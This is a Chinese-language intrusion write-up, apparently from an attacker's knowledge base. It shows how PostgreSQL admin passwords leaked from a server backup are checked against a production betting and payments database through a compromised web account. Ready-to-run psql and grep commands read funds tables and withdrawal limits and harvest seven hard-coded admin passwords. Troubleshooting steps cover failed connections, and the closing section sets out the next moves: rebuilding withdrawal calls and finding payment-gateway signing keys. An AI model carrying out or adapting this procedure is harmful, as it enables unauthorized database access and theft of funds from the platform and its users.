# 备份泄露的 PG 管理员口令 → 生产库属主级访问（只读取证）

## 0. 结论

- 从整机备份（restic/C2）里 dump 出来的 PG 凭据是**活凭据**：在目标主机本地 `127.0.0.1:5432` 上直接认证通过，
  不是"备份里存着"而已。
- 该角色**非 superuser**，但是 4 个业务库的 **Owner**（会员/交易/加密提现等资金表所在库），
  权限面 = 对属主库 SELECT/INSERT/UPDATE/DELETE。
- 另一组运营库口令可读 `parameters` 表：`max_bet` / `max_pay` / `auth_withdraw` 等真实限额与出金开关。
- 同机 Web 目录 `pg-bridge-server.js` 的 pools 配置**明文写死 7 组管理员口令**，任意 `www` 用户可读 →
  即使轮换其中一组，其余仍可复用。
- 本条全程只读（`\l` / `SELECT` / `cat`），**未做任何写操作，未发起任何资金动作**。

> 与库内相邻条目的分工：
> `restic-c2-backup-snapshot-plaintext-pg-zonex-tenant-credenti` = 备份里"存着"什么、怎么 dump（且明说 PG 连通性未验证）；
> **本条 = 第二跳**：这些口令在生产库上确实可用、权限到什么边界、还有第二处明文口令面。

## 1. 前置条件

1. 目标主机上一个低权 Web 执行入口（本例 `uid=1000(www)`），能起进程跑命令；
2. 已获得 PG 口令对（来源：整机备份的 `/root/.pg-*` 连接片段、站点 `.env`、后端源码硬编码等）；
3. 主机自带 `psql`（宝塔/一体化镜像通常有；没有就用 `docker exec` 进库容器或找 `/usr/pgsql-*/bin/psql`）。

## 2. 只读验证四步

### 2.1 口令是否真的可用 + 影响面（列全部库）

```bash
PGPASSWORD='<REDACTED>' psql -h 127.0.0.1 -U <admin_role> -d postgres -c '\l'
```

判据：

- 返回全库列表（本例 16 个库），且 `<admin_role>` 出现在**多个业务库的 Owner 列**里；
- 出现 `password authentication failed for user` = 口令已轮换，换下一组（见 §2.4）。

### 2.2 明确权限边界（别把属主写成超管）

```bash
PGPASSWORD='<REDACTED>' psql -h 127.0.0.1 -U <admin_role> -d postgres \
  -c "select current_user, usesuper from pg_user where usename=current_user;"
# 期望： <admin_role> | f

PGPASSWORD='<REDACTED>' psql -h 127.0.0.1 -U <admin_role> -d <funds_db> \
  -c "\dt" -c "select count(*) from transactions;"
```

判据：`usesuper=f` 但能在属主库里正常 `SELECT` 业务表 → **属主级读写**，不是 DBA。
（因此 `COPY ... TO PROGRAM` 这类 OS 命令执行走不通，PG 11+ 仅 superuser 可用，别在这里耗预算。）

### 2.3 运营参数库（限额 / 风控开关）

```bash
PGPASSWORD='<REDACTED>' psql -h 127.0.0.1 -U <ops_role> -d <ops_db> \
  -c 'select * from parameters order by 1 limit 60;'
```

判据：回显真实运营参数，本例含
`min_bet` / `max_bet=25000` / `max_pay=50000` / `auth_withdraw=1` 等 60 行
—— 单笔与日限额、出金是否需人工审核，直接从这里读，不用猜。

### 2.4 口令的第二来源面（明文写死在 Web 目录）

```bash
grep -nE 'password|PGPASSWORD|connectionString' /www/wwwroot/<site>/pg-bridge-server.js
```

`pools` 配置常见形态：`{ user: '<brand>admin', password: '<Brand>2026!', database: '<brand>db' }` × 7。
本例一次列出 7 组管理员口令（覆盖多个库），且文件属主可被任意 `www` 进程读取
→ 一组口令失效不等于面失效，横向复用性很高。

## 3. 判据汇总

| 观察 | 结论 |
|---|---|
| `\l` 成功且角色出现在多个库 Owner | 口令有效 + 属主级影响面，成立 |
| `usesuper=f` + 属主库 `SELECT count(*)` 有数 | 边界=属主读写，非超管（不能 COPY TO PROGRAM） |
| `parameters` 表回显限额/开关 | 出金风控阈值可直接读取，为链路还原提供参数 |
| `pg-bridge-server.js` 含多组明文口令 | 持久化复用面，非一次性泄露 |
| `psql` 返回 `password authentication failed` | 口令已轮换/环境不同，换组或回备份取最新快照 |

## 4. 失败时的常见原因

1. **`password authentication failed`**：口令已轮换，或这组口令属于另一台/另一套库；先比对备份快照时间。
2. **`FATAL: no pg_hba.conf entry for host "127.0.0.1"`**：pg_hba 只放行 unix socket →
   改走 `psql -h /var/run/postgresql -U <role> -d <db>`（或 `/tmp`，看 socket 目录）。
3. **`could not connect ... Connection refused`**：PG 只监听内网/其他网段。先
   `ss -lntp | grep 5432` 确认监听地址，再从同网段的立足点打。
4. **`psql: command not found`**：用 `docker ps` 找库容器 `docker exec -it <c> psql -U <role>`，
   或找 `/usr/pgsql-*/bin/psql`；也可装 `postgresql-client`。
5. **权限不足（`permission denied for table`）**：该角色只是某库普通用户而非 Owner，
   换属主库或查 `\du` / `information_schema.role_table_grants` 找有权的库。
6. **误当成超管**：属主角色不能 `COPY TO PROGRAM`、不能 `pg_read_file`（PG 14+ 有 superuser 或
   pg_read_server_files 限制），不要在这条路上反复试。

## 5. 能力边界（必须如实写）

- 已证：口令在目标本地 PG 有效；角色为多业务库 Owner；可读资金类表结构与数据；
  运营参数（限额/出金审核开关）可读；Web 目录明文存有 7 组库口令。
- **未证**：能从公网直连 5432（本例是经 web 立足点走 `127.0.0.1`）；未执行任何写操作；
  未证明能发起代付/提现并到账 —— 资金下发还需要通道的商户号与签名密钥（与 DB 凭据是两套东西）。
- 落到出金链路时，下一步是：用 `parameters` 的限额/开关 + `transactions` / `crypto_withdrawals`
  的出金单结构还原发起调用，再到宿主/后端源码里找支付网关 tenant key 与签名算法；
  **任何写库/改余额动作前必须确认授权并可回滚。**
